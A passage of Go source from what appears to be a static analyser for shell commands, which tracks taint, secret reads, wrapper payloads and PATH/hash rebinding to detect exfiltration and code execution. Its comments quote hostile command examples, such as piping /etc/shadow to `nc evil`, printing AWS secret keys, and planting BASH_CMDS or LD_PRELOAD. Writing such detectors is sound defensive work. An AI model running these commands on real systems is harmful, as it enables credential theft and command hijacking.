		it.setStatus(name)
		return name, cmd, true
	}
	if base == name {
		return name, cmd, false
	}
	rebound := *cmd
	rebound.Name = base
	if sinkName(base, argv) == "" {
		// The trusted hashed path names a non-sink binary: the shell sink is
		// not what runs, so the payload walk does not apply either.
		e := it.markTopEffectFlow("hashed name "+strconv.Quote(name)+" is bound to "+strconv.Quote(hashed), it.sinkFlowRole(cmd))
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: sourceLoc(cmd.Pos, it.prog.File)})
		it.elevateWrappers(cmd, effStart)
		it.setStatus(name)
		return base, &rebound, true
	}
	return base, &rebound, false
}

// outTaintOf returns the provenance of the data a command writes to its standard
// output, given the effects it contributes and the provenance of what it reads
// on standard input. It is deliberately a per-command over-approximation: a
// command may echo to stdout anything it read (filesystem reads, credential
// access) or was fed on stdin, and network responses it received are
// attacker-influenced. Keeping the join per-command — and not per-script — is
// what makes an egress pairing a real data flow rather than mere co-occurrence.
// outTaintOf folds the provenance of a command's effects into the taint of what
// it writes to standard output: what a command read (or was fed) is what the
// next pipeline stage receives. stdinTaint is the provenance of the command's
// own input, joined first.
// noteHistoryLoad records in Σ the provenance of the history file a statement
// loads (`history -r FILE`, `history -n FILE`, `fc -R FILE`), taken from the
// read the statement's own effects report, and forgets it on `history -c`
// (Finding 112).
func (it *interp) noteHistoryLoad(name string, nameOK bool, argv []string, effStart int) {
	if !nameOK {
		return
	}
	switch {
	case historyClears(name, argv):
		it.state.HistoryTaint = engine.TaintBottom()
	case historyLoads(name, argv):
		it.state.HistoryTaint = it.state.HistoryTaint.Join(it.outTaintOf(it.effs[effStart:], engine.TaintBottom()))
	}
}

func (it *interp) outTaintOf(effs []engine.Effect, stdinTaint engine.Taint) engine.Taint {
	t := stdinTaint
	for _, e := range effs {
		switch e.Kind {
		case engine.KindFSRead:
			t = t.Join(e.Taint)
			for _, tg := range e.Target.Targets() {
				if engine.SecretPath(tg) {
					t = t.Join(engine.TaintOf(engine.TaintSecret))
				}
			}
		case engine.KindFSWrite:
			// An archive or a converted copy the command wrote from credential
			// material (`tar czf /tmp/x /etc/shadow`, `7z a -so x.gz SECRET`,
			// `cpio -o`) carries that material when the write target is
			// standard output, so the output is secret-bearing exactly as the
			// read was (Findings 125/126).
			t = t.Join(e.Taint)
			for _, tg := range e.Target.Targets() {
				if engine.SecretPath(tg) {
					t = t.Join(engine.TaintOf(engine.TaintSecret))
				}
			}
		case engine.KindCredAccess:
			t = t.Join(e.Taint).Join(engine.TaintOf(engine.TaintSecret))
		case engine.KindEnvRead:
			// A credential held in the environment is a secret source exactly as
			// the file that holds it is: `printenv AWS_SECRET_ACCESS_KEY` writes
			// the token to stdout, so the next pipeline stage carries secret data
			// (Finding 7). Only a credential-SHAPED variable name qualifies, so a
			// read of PATH or HOME taints nothing.
			t = t.Join(e.Taint)
			if engine.IsSecretRead(e) {
				t = t.Join(engine.TaintOf(engine.TaintSecret))
			}
			// The variable's provenance in Σ is the other source of the label:
			// `export F=$(cat key); printenv F` reads F, whose value Σ knows to
			// be secret although the name F is not credential-shaped (Finding
			// 77).
			for _, name := range e.Target.Targets() {
				if v := it.state.Get(name); v != nil && v.Set && !v.Taint.IsTop() && v.Taint.Contains(engine.TaintSecret) {
					t = t.Join(engine.TaintOf(engine.TaintSecret))
				}
			}
		case engine.KindNetIngress:
			t = t.Join(engine.TaintOf(engine.TaintUntrusted))
		}
	}
	return t
}

// promoteEnvReadTaint joins the provenance Σ holds for a named variable onto
// the EnvRead effects a statement emitted for it: `export F=$(cat key); printenv
// F` reports EnvRead[F] through the binder with no taint of its own, while Σ
// knows F holds the key. The label makes the read a secret source (IsSecretRead)
// and the egress that carries it a sink (Finding 77).
func (it *interp) promoteEnvReadTaint(effStart int) {
	for i := effStart; i < len(it.effs); i++ {
		e := &it.effs[i]
		if e.Kind != engine.KindEnvRead {
			continue
		}
		for _, name := range e.Target.Targets() {
			if v := it.state.Get(name); v != nil && v.Set && !v.Taint.IsTop() && v.Taint.Contains(engine.TaintSecret) {
				e.Taint = e.Taint.Join(engine.TaintOf(engine.TaintSecret))
			}
		}
	}
}

// setStatus records the exit status of a command when it is statically known.
func (it *interp) setStatus(name string) {
	switch name {
	case "true", ":":
		it.status, it.statusKnown = 0, true
	case "false":
		it.status, it.statusKnown = 1, true
	default:
		it.statusKnown = false
	}
}

// expandAliasInvocation expands one level of alias expansion: it parses the
// body and returns the command name and argv the invocation stands for.
//
// A body that reduces to a name plus literal words is reduced exactly as
// before — the binder then reports the alias chain — while a body carrying a
// wrapper chain, environment assignments or an expansion-bearing word cannot be
// reduced that way without silently dropping what it runs, so it is expanded
// against Σ and returned as a whole rewritten Command (Findings 19/20). The
// boolean is false when the body cannot be reduced at all (not one simple
// command, or a statement-level redirection): the caller then stops expanding
// and the binder degrades the body to ⊤.
func (it *interp) expandAliasInvocation(body string, cmd *Command, callArgv []string) (string, []string, *Command, bool) {
	p := Parse(Bash, "<alias>", body)
	if p.Top || len(p.Stmts) != 1 {
		return "", nil, nil, false
	}
	s := p.Stmts[0]
	if s == nil || s.Kind != KindSimple || s.Cmd == nil || s.Cmd.Name == "" {
		return "", nil, nil, false
	}
	// An alias body carrying a statement-level redirection cannot be reduced
	// to a name plus argument words without dropping the redirection's effects.
	// Reject it so the invocation falls through to the binder, whose
	// tokenizeAlias applies the same rule and degrades the body to ⊤ rather
	// than silently under-reporting (no-silent-miss).
	if len(s.Redirs) > 0 {
		return "", nil, nil, false
	}
	if !it.aliasBodyNeedsExpansion(s.Cmd) {
		args := make([]string, 0, len(s.Cmd.Args))
		for _, w := range s.Cmd.Args {
			args = append(args, w.Value)
		}
		return s.Cmd.Name, append(args, callArgv...), nil, true
	}
	return it.expandAliasBody(body, cmd)
}

// aliasBodyNeedsExpansion reports whether an alias body carries something the
// name-plus-literal-words reduction would drop: a wrapper chain (whose
// elevation the binder derives from Cmd.Wrappers), an environment assignment
// (an EnvWrite), a word that is not a literal — copying its empty Value would
// turn `@$HOME/.ssh/id_rsa` into an empty operand — a command/process
// substitution, whose code the reduction never executes, or a find(1) exec
// action, whose payload command line the reduction would hand to the binder as
// find's own operands.
func (it *interp) aliasBodyNeedsExpansion(c *Command) bool {
	if c == nil {
		return false
	}
	if len(c.Wrappers) > 0 || len(c.Assigns) > 0 {
		return true
	}
	for _, w := range c.Args {
		if w == nil {
			continue
		}
		if !w.Literal || wordHasSubst(w) {
			return true
		}
	}
	if c.Name == "find" && len(it.norm.findPayloadsOfWords(c.Args)) > 0 {
		return true
	}
	return false
}

// expandAliasBody rewrites an alias invocation into the invocation its body
// performs, with the body's own wrappers peeled, its environment assignments
// lifted, and every word expanded against the current Σ — exactly the treatment
// a directly written invocation of the body receives.
func (it *interp) expandAliasBody(body string, cmd *Command) (string, []string, *Command, bool) {
	parser := syntax.NewParser(syntax.Variant(syntax.LangBash))
	file, err := parser.Parse(strings.NewReader(body), "<alias>")
	if err != nil || file == nil || len(file.Stmts) != 1 {
		return "", nil, nil, false
	}
	st := file.Stmts[0]
	if st == nil || len(st.Redirs) > 0 {
		return "", nil, nil, false
	}
	ce, ok := st.Cmd.(*syntax.CallExpr)
	if !ok || len(ce.Args) == 0 {
		return "", nil, nil, false
	}

	// Peel the body's own wrappers with the normalizer's peel set and lift the
	// environment assignments they donate, so the wrapper chain reaches the
	// binder's elevation pass instead of being read as argv words.
	wrappers, wEnv, effArgs, start := it.norm.unwrap(ce.Args)
	assigns := make([]*Assign, 0, len(ce.Assigns)+len(wEnv))
	for _, a := range ce.Assigns {
		assigns = append(assigns, it.norm.assign(a, ""))
	}
	assigns = append(assigns, wEnv...)
	// Expand the words the peel consumed too, so a substitution inside a
	// wrapper option still runs (mirrors the call-site treatment).
	for _, w := range effArgs[:start] {
		it.expandFields(w)
	}
	rest := effArgs[start:]
	if len(rest) == 0 {
		return "", nil, nil, false
	}

	// Every word is anchored at the call site: the body's own offsets are
	// relative to the alias text, and a why-trace pointing into it would name a
	// position the analysed source does not have.
	pos := cmd.Pos
	ew0 := it.expandFields(rest[0])
	if !ew0.known || len(ew0.fields) == 0 {
		return "", nil, nil, false
	}
	name := ew0.fields[0]
	args := make([]*Word, 0, len(rest)+len(cmd.Args))
	for _, f := range ew0.fields[min(1, len(ew0.fields)):] {
		args = append(args, &Word{Value: f, Literal: true, Taint: ew0.taint, Pos: pos})
	}
	for _, w := range rest[1:] {
		ew := it.expandFields(w)
		if !ew.known || len(ew.fields) == 0 {
			// An unquoted, wholly-unknown expansion yields no field: keep a
			// dynamic operand so the target degrades to ⊤, not to ⊥.
			args = append(args, &Word{Value: "", Literal: false, Taint: ew.taint, Pos: pos, Dir: it.wordDir(w, false)})
			continue
		}
		for _, f := range ew.fields {
			args = append(args, &Word{Value: f, Literal: ew.known, Taint: ew.taint, Pos: pos, Dir: it.wordDir(w, ew.known)})
		}
	}
	args = append(args, cmd.Args...)

	rw := &Command{
		Pos:        pos,
		Name:       name,
		NameWord:   &Word{Value: name, Literal: true, Pos: pos},
		Args:       args,
		Wrappers:   wrappers,
		Assigns:    assigns,
		StdinTaint: cmd.StdinTaint,
		Redirs:     cmd.Redirs,
	}

	// The body's environment assignments carry the same effects a directly
	// written invocation of the body receives (Finding 88). The rewritten
	// command is handed to dispatch, whose early-return paths (a shell-only
	// builtin, a code-executing builtin, a dynamically named command) never
	// reach the binder that emits EnvWrite for cmd.Assigns, and the binder has
	// no view of the exec-bearing variable set: `alias x='env LD_PRELOAD=…'; x`
	// reported EnvWrite only (allowed by a CodeExec-denying policy) and
	// `alias x='A=1 true'; x` reported no effect at all. Emitting both effects
	// here restores parity with the direct spelling; a duplicate EnvWrite merges
	// with the binder's on (kind, mode) during normalization.
	for _, a := range assigns {
		if a == nil || a.Name == "" {
			continue
		}
		var (
			val   string
			known bool
			taint engine.Taint
		)
		if a.Value != nil {
			val, known, taint = a.Value.Value, a.Value.Literal, a.Value.Taint
		}
		ew := envWriteEffect(a.Name, taint)
		it.effs = append(it.effs, ew)
		it.derive(ew, engine.Atom{Kind: engine.AtomLiteral, Text: a.Name, Loc: sourceLoc(pos, it.prog.File)})
		if ee, ok := ExecEnvEffect(a.Name, val, known, taint); ok {
			it.effs = append(it.effs, ee)
			it.derive(ee, engine.Atom{Kind: engine.AtomLiteral, Text: a.Name, Loc: sourceLoc(pos, it.prog.File)})
		}
	}
	argv := make([]string, 0, len(args))
	for _, w := range args {
		argv = append(argv, w.Value)
	}
	return name, argv, rw, true
}

// commandStringPayload analyses the command string a command-string wrapper
// carries (Finding 2). present is false when the line has no such option, so
// the wrapper's own binding stands; otherwise the payload is either bound as
// the invocation it performs or degraded to ⊤ CodeExec — the wrapper's row
// models the operand as a bare ProcSpawn, and that bounded spawn must never be
// the whole report for a line that runs an arbitrary command.
func (it *interp) commandStringPayload(name string, nameOK bool, argv []string, cmd *Command) bool {
	if nameOK {
		// A wrapper written with a path prefix or escaping names the same
		// program (`/usr/bin/su -c …`), so the table lookup uses the reduced
		// name while the report keeps the original spelling in the position.
		name = wrapperName(name)
	}
	var text string
	var literal, present bool
	if nameOK && commandStringWrappers[name] {
		text, literal, present = wrapperCommandString(name, argv, cmd)
	}
	if !present {
		// The command string may also sit on a wrapper of the line
		// (`flock -c CMD FILE`), whose option words the normalizer recorded
		// instead of leaving them in argv.
		for _, w := range cmd.Wrappers {
			if w == nil || !commandStringWrappers[w.Name] {
				continue
			}
			if text, literal, present = wrapperOptionsCommandString(w.Name, w.Options); present {
				name = w.Name
				break
			}
		}
	}
	if !present {
		// No -c command string: runuser/su/script may still name their payload
		// as positional words (`runuser -u root -- cat …`, `su root cat …`,
		// `script FILE cat …`), which must be analysed as the invocation the
		// wrapper performs (Finding 7).
		return it.positionalWrapperPayload(name, nameOK, argv, cmd)
	}
	loc := sourceLoc(cmd.Pos, it.prog.File)
	atom := engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: loc}
	payload, bound := it.commandStringInvocation(text)
	if !literal || !bound {
		e := it.markTopEffect("wrapper payload is a command string the analysis cannot bound")
		it.derive(e, atom)
		return true
	}
	anchorCommand(payload, cmd.Pos)
	pArgs := make([]string, 0, len(payload.Args))
	for _, w := range payload.Args {
		pArgs = append(pArgs, w.Value)
	}
	it.dispatch(payload.Name, true, false, pArgs, payload, len(it.effs))
	return true
}

// positionalWrapperPayload analyses the argv-word payload of a wrapper whose
// positional form names the command it runs (runuser, su, script, switch_root;
// Finding 7). The payload is the words after the wrapper's own options and
// fixed positionals; it is dispatched as the invocation it performs, so
// `runuser -u root -- cat /etc/shadow | nc evil 1` reports the read and the
// exfiltration pair instead of a bare ProcSpawn. A payload whose command word
// is not statically known degrades to ⊤ through dispatch's dynamic-name path.
func (it *interp) positionalWrapperPayload(name string, nameOK bool, argv []string, cmd *Command) bool {
	if !nameOK || cmd == nil {
		return false
	}
	spec, ok := wrapperPositionalPayload[name]
	if !ok {
		return false
	}
	i := wrapperPositionalStart(spec, argv)
	if i >= len(argv) || i >= len(cmd.Args) {
		return false
	}
	words := cmd.Args[i:]
	nameWord := words[0]
	if nameWord == nil || nameWord.Value == "" {
		return false
	}
	payload := &Command{
		Pos:        cmd.Pos,
		Name:       nameWord.Value,
		NameWord:   nameWord,
		Args:       words[1:],
		StdinTaint: cmd.StdinTaint,
	}
	pArgs := make([]string, 0, len(words)-1)
	for _, w := range words[1:] {
		pArgs = append(pArgs, w.Value)
	}
	it.dispatch(payload.Name, nameWord.Literal, false, pArgs, payload, len(it.effs))
	return true
}

// wrapperOptionsCommandString is wrapperCommandString over a wrapper's recorded
// option words. The normalizer keeps the option and its value as separate
// entries and records the `@` placeholder for a value it could not resolve, so
// an `@` marks the payload as statically unknown.
func wrapperOptionsCommandString(name string, opts []string) (text string, literal, present bool) {
	valueOpts := wrapperCommandStringOpts[name]
	if valueOpts == nil {
		return "", false, false
	}
	for i := 0; i < len(opts); i++ {
		v := opts[i]
		spec, val, attached := v, "", false
		if k := strings.IndexByte(v, '='); k > 0 && strings.HasPrefix(v, "--") {
			spec, val, attached = v[:k], v[k+1:], true
		} else if strings.HasPrefix(v, "-c") && len(v) > 2 && !strings.HasPrefix(v, "--") {
			spec, val, attached = "-c", v[2:], true
		}
		if !valueOpts[spec] {
			continue
		}
		if attached {
			return val, val != "@", true
		}
		if i+1 >= len(opts) {
			return "", false, true
		}
		return opts[i+1], opts[i+1] != "@", true
	}
	return "", false, false
}

// wrapperCommandStringOpts names, per command-string wrapper, the options whose
// value is the shell command the wrapper runs.
var wrapperCommandStringOpts = map[string]map[string]bool{
	"su":      {"-c": true, "--command": true, "--session-command": true},
	"runuser": {"-c": true, "--command": true},
	"script":  {"-c": true, "--command": true},
	"flock":   {"-c": true, "--command": true},
}

// implicitShellWrappers are the wrappers whose command-less form starts a
// shell that reads commands from standard input: su/runuser (an interactive or
// login shell), chroot (${SHELL} -i), script (a pty running the shell), newgrp
// (a new shell execution environment) and switch_root (NEW_INIT is typically a
// shell). With a payload of their own (`su root cmd`, `chroot /mnt cmd`,
// `script FILE cmd`) the payload is analysed instead, so only the payload-less
// form is an implicit shell.
var implicitShellWrappers = map[string]wrapperPositionalSpec{
	"su":          {fixed: 1, valueOpts: optSet("-s", "--shell", "-w", "--whitelist-environment")},
	"runuser":     {fixed: 1, fixedUnless: optSet("-u", "--user"), valueOpts: optSet("-u", "--user", "-g", "--group", "-G", "--supp-group", "-s", "--shell")},
	"chroot":      {fixed: 1, valueOpts: optSet("-u", "--user", "-g", "--group", "-G", "--supp-group")},
	"script":      {fixed: 1, valueOpts: optSet("-f", "--log-file", "-e", "--return", "-q", "--quiet", "-t", "--timing", "-a", "--append", "-O", "--log-out", "-I", "--log-in", "-T", "--log-io")},
	"newgrp":      {fixed: 1},
	"switch_root": {fixed: 2, valueOpts: optSet("-c", "--console")},
}

// implicitShellStdin reports whether name is a wrapper whose payload-less form
// runs a shell reading standard input. A `-c` command string is the analysed
// command-string form, and a positional payload (`su root cmd`) is analysed as
// the invocation it performs, so neither is an implicit shell.
func implicitShellStdin(name string, argv []string) bool {
	spec, ok := implicitShellWrappers[name]
	if !ok {
		return false
	}
	for _, v := range argv {
		if v == "-c" || v == "--command" || v == "--session-command" {
			return false
		}
	}
	return wrapperPositionalStart(spec, argv) >= len(argv)
}

// wrapperPositionalSpec names, per command-string wrapper, the shape of its
// *positional* payload: the fixed words before the command (`su USER CMD`,
// `script FILE CMD`, `switch_root NEW_ROOT NEW_INIT`) and the options that
// consume a value. A wrapper's positional form passes the remaining words to a
// shell or execs them directly (man su: "additional arguments … are passed to
// the shell"; man runuser/script), so the payload is the invocation the line
// performs and must be analysed rather than bound as a bare ProcSpawn
// (Finding 7).
type wrapperPositionalSpec struct {
	fixed     int
	valueOpts map[string]bool
	// fixedUnless names options whose presence supplies the fixed positional's
	// value, so the positional is not consumed again (`runuser -u root CMD`
	// takes root from -u, while `runuser root CMD` takes it positionally).
	fixedUnless map[string]bool
}

var wrapperPositionalPayload = map[string]wrapperPositionalSpec{
	"runuser": {fixed: 1, fixedUnless: optSet("-u", "--user"),
		valueOpts: optSet("-u", "--user", "-g", "--group", "-G", "--supp-group",
			"-s", "--shell", "-w", "--whitelist-environment", "-t", "--timeout")},
	"su": {fixed: 1, valueOpts: optSet("-s", "--shell", "-w", "--whitelist-environment",
		"-g", "--group", "-G", "--supp-group", "-R", "--chroot")},
	"script": {fixed: 1, valueOpts: optSet("-f", "--log-file", "-e", "--return",
		"-q", "--quiet", "-t", "--timing", "-a", "--append", "-O", "--log-out",
		"-I", "--log-in", "-T", "--log-io")},
	"switch_root": {fixed: 2, valueOpts: optSet("-c", "--console")},
}

// wrapperPositionalStart returns the argv index of the positional payload's
// first word: the wrapper's own options (and their values) and its fixed
// positional words are consumed, and a `--` terminator is skipped. A `-` word
// is su's login flag, not a positional.
func wrapperPositionalStart(spec wrapperPositionalSpec, argv []string) int {
	i := 0
	fixedSupplied := false
	for i < len(argv) {
		v := argv[i]
		if v == "--" || v == "-" {
			i++
			continue
		}
		if len(v) > 1 && v[0] == '-' {
			name, attached := v, false
			if k := strings.IndexByte(v, '='); k > 0 && strings.HasPrefix(v, "--") {
				name, attached = v[:k], true
			}
			if spec.fixedUnless[name] {
				fixedSupplied = true
			}
			if spec.valueOpts[name] && !attached {
				i += 2
			} else {
				i++
			}
			continue
		}
		break
	}
	if !fixedSupplied {
		for j := 0; j < spec.fixed && i < len(argv); j++ {
			i++
		}
	}
	if i < len(argv) && argv[i] == "--" {
		i++
	}
	return i
}

// wrapperCommandString locates the payload string of a command-string wrapper
// among the invocation's words. literal reports that the word carrying the
// string is statically known; present reports that the option appears at all.
func wrapperCommandString(name string, argv []string, cmd *Command) (text string, literal, present bool) {
	opts := wrapperCommandStringOpts[name]
	if opts == nil || cmd == nil {
		return "", false, false
	}
	for i := 0; i < len(argv); i++ {
		v := argv[i]
		spec, val, attached := v, "", false
		if k := strings.IndexByte(v, '='); k > 0 && strings.HasPrefix(v, "--") {
			spec, val, attached = v[:k], v[k+1:], true
		} else if strings.HasPrefix(v, "-c") && len(v) > 2 && !strings.HasPrefix(v, "--") {
			spec, val, attached = "-c", v[2:], true
		}
		if !opts[spec] {
			continue
		}
		if attached {
			// The value was written on the option word itself, so its
			// literalness is the option word's.
			lit := true
			if i < len(cmd.Args) && cmd.Args[i] != nil {
				lit = cmd.Args[i].Literal
			}
			return val, lit, true
		}
		if i+1 >= len(argv) {
			return "", false, true
		}
		lit := true
		if i+1 < len(cmd.Args) && cmd.Args[i+1] != nil {
			lit = cmd.Args[i+1].Literal
		}
		return argv[i+1], lit, true
	}
	return "", false, false
}

// commandStringInvocation parses a wrapper's command string as the shell line it
// is and reduces it to one invocation. bound is false for anything the analysis
// cannot express as a single static argv — a pipeline, a compound command, a
// redirection, a variable expansion — which the caller degrades to ⊤ rather
// than guessing.
func (it *interp) commandStringInvocation(text string) (*Command, bool) {
	if text == "" || it.norm == nil {
		return nil, false
	}
	parser := syntax.NewParser(syntax.Variant(syntax.LangBash))
	file, err := parser.Parse(strings.NewReader(text), "<payload>")
	if err != nil || file == nil || len(file.Stmts) != 1 {
		return nil, false
	}
	st := file.Stmts[0]
	if st == nil || len(st.Redirs) > 0 {
		return nil, false
	}
	ce, ok := st.Cmd.(*syntax.CallExpr)
	if !ok || len(ce.Args) == 0 || len(ce.Assigns) > 0 {
		return nil, false
	}
	args := make([]*Word, 0, len(ce.Args))
	for _, a := range ce.Args {
		w := it.norm.word(a)
		if w == nil || !w.Literal || w.Value == "" {
			return nil, false
		}
		args = append(args, w)
	}
	return &Command{
		Name:     args[0].Value,
		NameWord: args[0],
		Args:     args[1:],
	}, true
}

// anchorCommand re-points every word of a synthesised command (and the command
// itself) at the position of the statement it was derived from, so the
// why-trace never cites a position inside a fragment that has none.
func anchorCommand(cmd *Command, pos Pos) {
	if cmd == nil {
		return
	}
	cmd.Pos = pos
	if cmd.NameWord != nil {
		cmd.NameWord.Pos = pos
	}
	for _, w := range cmd.Args {
		if w != nil {
			w.Pos = pos
		}
	}
}

// wordQuoted reports whether a command word was written with quoting or
// backslash escaping. The normalizer keeps backslash escapes in a literal's
// value, so an escaped character shows up as a backslash in the word's literal
// text; bash expands an alias only for an unquoted command word.
func wordQuoted(w *syntax.Word) bool {
	if w == nil {
		return false
	}
	for _, p := range w.Parts {
		switch p := p.(type) {
		case *syntax.SglQuoted, *syntax.DblQuoted:
			return true
		case *syntax.Lit:
			if strings.ContainsRune(p.Value, '\\') {
				return true
			}
		}
	}
	return false
}

// resolutionState applies the builtins that rewrite how a LATER command word is
// resolved. They are kept apart from builtinState because their subject is the
// resolution table, not Σ.
func (it *interp) resolutionState(name string, argv []string) {
	switch name {
	case "unalias":
		it.unaliasState(argv)
	case "hash":
		it.hashState(argv)
	}
}

// resolutionScope is a snapshot of the shell's command-hash resolution state:
// the hash table plus the opaque-resolution marker. Every isolated scope
// (subshell, pipeline stage, background/coprocess job, substitution body) and
// every function call saves it and restores it, so a `hash -p` or a local PATH
// declaration cannot leak into the enclosing resolution state.
type resolutionScope struct {
	table  map[string]string
	opaque bool
	why    string
}

// cloneHashTable copies a command-hash table so a snapshot is not mutated by
// later `hash -p`/`hash -d` operations in the scope.
func cloneHashTable(t map[string]string) map[string]string {
	out := make(map[string]string, len(t))
	for k, v := range t {
		out[k] = v
	}
	return out
}

// saveResolutionScope captures the current resolution state.
func (it *interp) saveResolutionScope() resolutionScope {
	return resolutionScope{
		table:  cloneHashTable(it.hashTable),
		opaque: it.hashOpaque,
		why:    it.hashOpaqueWhy,
	}
}

// restoreResolutionScope puts a saved resolution state back.
func (it *interp) restoreResolutionScope(s resolutionScope) {
	it.hashTable = s.table
	it.hashOpaque = s.opaque
	it.hashOpaqueWhy = s.why
}

// inLocalScope reports whether name is declared local by an active function
// frame: an assignment to it dies when the declaring call returns.
func (it *interp) inLocalScope(name string) bool {
	for i := len(it.localVars) - 1; i >= 0; i-- {
		if it.localVars[i][name] {
			return true
		}
	}
	return false
}

// pushLocalScope starts a new local-declaration scope (a function call or an
// isolated subshell-like scope) with no local names.
func (it *interp) pushLocalScope() {
	it.localVars = append(it.localVars, map[string]bool{})
	it.localSaved = append(it.localSaved, nil)
}

// popLocalScope ends the innermost local scope and returns the bindings its
// executed local declarations shadowed, for the caller to restore.
func (it *interp) popLocalScope() []savedVar {
	n := len(it.localVars)
	if n == 0 {
		return nil
	}
	saved := it.localSaved[n-1]
	it.localVars = it.localVars[:n-1]
	it.localSaved = it.localSaved[:n-1]
	return saved
}

// declareLocal marks name local in the innermost scope and snapshots the
// binding it shadows. It reports whether the name became local now: a repeated
// `local NAME` keeps the local binding rather than reshadowing the caller.
func (it *interp) declareLocal(name string) bool {
	n := len(it.localVars)
	if n == 0 || it.localVars[n-1][name] {
		return false
	}
	it.localVars[n-1][name] = true
	it.localSaved[n-1] = append(it.localSaved[n-1], it.snapshotVar(name))
	return true
}

// opaqueResolutionScoped records that name resolution is no longer provable,
// keeping the first cause so the ⊤ effect names it. The mutation may be local
// to an enclosing function call: a non-local mutation increments
// nonLocalResMutations so the function call does not restore the state away;
// a local one is undone by callFunc when the call returns.
func (it *interp) opaqueResolutionScoped(why string, local bool) {
	if !local {
		it.nonLocalResMutations++
		it.nonLocalOpaque++
	}
	if !it.hashOpaque {
		it.hashOpaque = true
		it.hashOpaqueWhy = why
	}
}

// systemPathDirs are the directories whose contents the host model treats as
// fixed: a PATH entry from one of them still names the binary the knowledge
// base documents for the name. /usr/local/* is absent on purpose: package
// managers install there without root, so a leading entry from it does not pin
// the documented binary (dx24).
var systemPathDirs = map[string]bool{
	"/bin": true, "/sbin": true,
	"/usr/bin": true, "/usr/sbin": true,
}

// isBashCMDSName reports whether a variable name (possibly subscripted) is
// BASH_CMDS, the shell's command-hash table exposed as an array: `BASH_CMDS[cat]=
// /tmp/evil` installs the binding `hash -p /tmp/evil cat` installs (Finding 90).
func isBashCMDSName(name string) bool {
	return name == "BASH_CMDS" || strings.HasPrefix(name, "BASH_CMDS[")
}

// pathRebinds reports whether an assignment to PATH can change which binary a
// later command word resolves to (Finding 90). Appending keeps the existing
// entries ahead of the new ones, and a value whose leading entry is a fixed
// system directory still resolves every documented name to the binary the
// knowledge base describes. Anything else — an unknown value, a relative or
// empty leading element, or a caller-chosen directory ahead of the system ones
// — leaves the mapping from name to binary unprovable.
func pathRebinds(known bool, val string, appendAssign bool) bool {
	if appendAssign {
		return false
	}
	if !known {
		return true
	}
	first, _, _ := strings.Cut(val, ":")
	switch {
	case first == "":
		// An empty leading element means the current directory.
		return true
	case !strings.HasPrefix(first, "/"):
		return true
	}
	return !systemPathDirs[path.Clean(first)]
}

// trustedHashPath reports whether a `hash -p PATH NAME` binding pins NAME to a
// binary the knowledge base documents. Only an absolute path whose directory is
// one of the fixed system directories qualifies — the same set pathRebinds
// trusts for a PATH entry — because only there does the basename name the
// documented binary rather than a caller-placed file (Finding 51). The second
// result is that basename.
func trustedHashPath(p string) (string, bool) {
	if p == "" || !strings.HasPrefix(p, "/") {
		return "", false
	}
	clean := path.Clean(p)
	if !systemPathDirs[path.Dir(clean)] {
		return "", false
	}
	base := path.Base(clean)
	if base == "" || base == "/" || base == "." {
		return "", false
	}
	return base, true
}

// leadingPersistentScope reports whether the walk is inside the persistent
// root scope and no command other than `cd` has been bound: a PATH plant here
// is the script's opening state, which the shell's resolution scope carries
// even when no later command is statically visible (dx24/dx25). The `cd`
// exemption keeps the harness's workspace-grounding prefix (`cd <base> &&`)
// transparent: the old classifier's position-awareness is over the raw
// command, not the grounding wrapper.
func (it *interp) leadingPersistentScope() bool {
	if it.scopeDepth != 0 {
		return false
	}
	base := it.persistentCmdBase
	if base < 0 || base > len(it.cmds) {
		base = 0
	}
	for _, c := range it.cmds[base:] {
		if commandBase(c.Name) != "cd" {
			return false
		}
	}
	return true
}

// pathPlantShadow degrades a leading, persistent PATH plant to ⊤: what the
// planted search path resolves later commands to is beyond static analysis,
// and the plant alone is resolution state the report must assume (dx24/dx25).
func (it *interp) pathPlantShadow(name string, known bool, val string, appendAssign bool, pos Pos) {
	if name != "PATH" || !it.leadingPersistentScope() || !pathRebinds(known, val, appendAssign) {
		return
	}
	e := it.markTopEffect("leading PATH plant leaves later name resolution unprovable: assuming ⊤ (CodeExec)")
	it.derive(e, engine.Atom{Kind: engine.AtomLiteral, Text: name, Loc: sourceLoc(pos, it.prog.File)})
}

// resolutionAssign applies the resolution-state half of a variable assignment.
// PATH selects which binary a command word resolves to and BASH_CMDS *is* the
// command-hash table, so an assignment to either changes what a later command
// word runs without the report saying so (Findings 76, 90). The assignment's
// own effect is emitted by the caller; this only records that the name tables
// can no longer be reconstructed. elementOnly says the write is a `PATH[N]`
// element write that keeps the scalar (a subscript statically >= 1): it
// cannot change what a later name resolves to, so it plants nothing.
func (it *interp) resolutionAssign(name string, elementOnly, appendAssign, known bool, val string) {
	it.resolutionAssignScoped(name, elementOnly, appendAssign, known, val, it.inLocalScope(name))
}

// resolutionAssignScoped is resolutionAssign for a caller that knows whether
// the assignment targets a function-local variable (a declaration builtin can be
// local without the name being in the active frame yet).
func (it *interp) resolutionAssignScoped(name string, elementOnly, appendAssign, known bool, val string, local bool) {
	if isBashCMDSName(name) {
		if known && val == "" {
			// Clearing the table (or one entry of it) removes bindings; it
			// installs none, so names resolve as themselves again.
			return
		}
		it.opaqueResolutionScoped("name resolution unbound after a write to BASH_CMDS", local)
		return
	}
	if name == "PATH" && !elementOnly && pathRebinds(known, val, appendAssign) {
		it.opaqueResolutionScoped("name resolution unbound after a PATH assignment", local)
	}
}

// pathSubscriptKeepsScalar reports whether a `PATH[SUBSCRIPT]` write leaves
// PATH's scalar value — the value command resolution reads — alone. bash keeps
// a scalar variable's value in element 0, so `PATH[0]=v` (also `PATH[00]=v`)
// rebinds it and `PATH[@]=v` / `PATH[*]=v` are the whole-array spelling of the
// same write (bash >= 4; bash 3.2 rejects them). `PATH[N]=v` with a subscript
// that is statically the number N >= 1 instead turns PATH into an indexed
// array whose element 0 keeps the old scalar, so resolution is unchanged. A
// subscript the analysis cannot pin down — dynamic, or an arithmetic
// expression — is a rebind: deciding it either way would guess
// (no-silent-miss).
func pathSubscriptKeepsScalar(sub string, known bool) bool {
	if !known {
		return false
	}
	n, err := strconv.Atoi(strings.TrimSpace(sub))
	return err == nil && n >= 1
}

// pathIndexKeepsScalar is pathSubscriptKeepsScalar for an assignment's
// subscript; an assignment without a subscript is the scalar write itself.
// A subscript that is not a plain word or literal (an arithmetic expression
// such as `1+1`) is not pinned, so it counts as a rebind.
func (it *interp) pathIndexKeepsScalar(idx syntax.ArithmExpr) bool {
	if w, ok := idx.(*syntax.Word); ok {
		sub, known, _ := it.expandLiteral(w)
